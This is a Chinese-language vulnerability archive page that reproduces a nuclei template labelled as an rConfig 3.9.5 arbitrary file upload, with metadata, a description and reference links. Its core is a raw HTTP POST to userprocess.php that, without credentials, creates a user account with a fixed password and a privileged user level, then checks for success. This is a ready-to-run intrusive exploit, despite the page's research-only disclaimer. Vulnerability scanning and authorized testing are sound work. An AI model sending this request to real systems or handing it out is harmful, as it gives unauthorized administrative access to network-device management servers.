---
title: 'rconfig-file-upload: rConfig 3.9.5 - Arbitrary File Upload'
cve: ''
severity: 高危
type: ''
vendor: rconfig
product: rConfig
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/rconfig-file-upload.yaml
biupoc_url: https://poc.biu.life/ti/MsrMucfgiTrd8FAhtnkE4ueXhYnJHxQWctVPhjsCN0wQPQdd8aKlu4MPbWI26M6w89Yc7aBRLRwdU_3d0g5E6Sd_gvlrAxPFmN8I
references:
- https://www.exploit-db.com/exploits/48878
- https://nvd.nist.gov/vuln/detail/CVE-2022-44384
- https://github.com/rapid7/metasploit-framework/blob/master/modules/exploits/linux/http/rconfig_vendors_auth_file_upload_rce.rb
- https://www.rapid7.com/blog/post/2021/06/25/metasploit-wrap-up-118/
- https://www.exploit-db.com/exploits/49665
- https://feedly.com/cve/vendors/rconfig
- https://www.cvedetails.com/cve/CVE-2020-12255/
- https://pentest-tools.com/vulnerabilities-exploits/rconfig-395-multiple-vulnerabilities_10276
- https://gist.github.com/farid007/9f6ad063645d5b1550298c8b9ae953ff
- https://www.rapid7.com/db/modules/exploit/linux/http/rconfig_ajaxarchivefiles_rce/
---

# rconfig-file-upload: rConfig 3.9.5 - Arbitrary File Upload

> 数据来源：[BiuPoC](https://poc.biu.life/ti/MsrMucfgiTrd8FAhtnkE4ueXhYnJHxQWctVPhjsCN0wQPQdd8aKlu4MPbWI26M6w89Yc7aBRLRwdU_3d0g5E6Sd_gvlrAxPFmN8I) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：rConfig
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

rConfig 3.9.5 is susceptible to an arbitrary file upload via the userprocess.php endpoint. An attacker can execute malware, obtain sensitive information, modify data, and/or gain full control over a compromised system without entering necessary credentials.

## PoC

```yaml
id: rconfig-file-upload

info:
  name: rConfig 3.9.5 - Arbitrary File Upload
  author: dwisiswant0
  severity: high
  description: |
    rConfig 3.9.5 is susceptible to an arbitrary file upload via the userprocess.php endpoint. An attacker can execute malware, obtain sensitive information, modify data, and/or gain full control over a compromised system without entering necessary credentials.
  reference:
    - https://www.rconfig.com/downloads/rconfig-3.9.5.zip
    - https://www.exploit-db.com/exploits/48878
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H
    cvss-score: 8.8
    cwe-id: CWE-434
    cpe: cpe:2.3:a:rconfig:rconfig:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    shodan-query: title:"rConfig"
    product: rconfig
    vendor: rconfig
  tags: rconfig,rce,edb,file-upload,instrusive,intrusive,vuln

http:
  - raw:
      - |
        POST /lib/crud/userprocess.php HTTP/1.1
        Host: {{Hostname}}
        Accept: */*
        Content-Type: multipart/form-data; boundary=01b28e152ee044338224bf647275f8eb
        Cookie: PHPSESSID={{randstr}}

        --01b28e152ee044338224bf647275f8eb
        Content-Disposition: form-data; name="username"

        {{randstr}}
        --01b28e152ee044338224bf647275f8eb
        Content-Disposition: form-data; name="passconf"

        Testing1@
        --01b28e152ee044338224bf647275f8eb
        Content-Disposition: form-data; name="password"

        Testing1@
        --01b28e152ee044338224bf647275f8eb
        Content-Disposition: form-data; name="email"

        test@{{randstr}}.tld
        --01b28e152ee044338224bf647275f8eb
        Content-Disposition: form-data; name="editid"


        --01b28e152ee044338224bf647275f8eb
        Content-Disposition: form-data; name="add"

        add
        --01b28e152ee044338224bf647275f8eb
        Content-Disposition: form-data; name="ulevelid"

        9
        --01b28e152ee044338224bf647275f8eb--

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "User {{randstr}} successfully added to Database"
        part: body

      - type: status
        status:
          - 302
# digest: 4b0a00483046022100be21844f3b2ca9e15ad00771d6cb7c399d5792bdbbf5be851b09d212095fcf44022100edb7b8eebded73f8a6696c192152c7bb5ea6be1b15219f7f71fa00745c30676c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_rconfig-file-upload-rconfig-3-9-5-arbitrary-file-upload.yaml`](../../pocs/2025/2025_rconfig-file-upload-rconfig-3-9-5-arbitrary-file-upload.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/rconfig-file-upload.yaml
- https://www.exploit-db.com/exploits/48878
- https://nvd.nist.gov/vuln/detail/CVE-2022-44384
- https://github.com/rapid7/metasploit-framework/blob/master/modules/exploits/linux/http/rconfig_vendors_auth_file_upload_rce.rb
- https://www.rapid7.com/blog/post/2021/06/25/metasploit-wrap-up-118/
- https://www.exploit-db.com/exploits/49665
- https://feedly.com/cve/vendors/rconfig
- https://www.cvedetails.com/cve/CVE-2020-12255/
- https://pentest-tools.com/vulnerabilities-exploits/rconfig-395-multiple-vulnerabilities_10276
- https://gist.github.com/farid007/9f6ad063645d5b1550298c8b9ae953ff
- https://www.rapid7.com/db/modules/exploit/linux/http/rconfig_ajaxarchivefiles_rce/
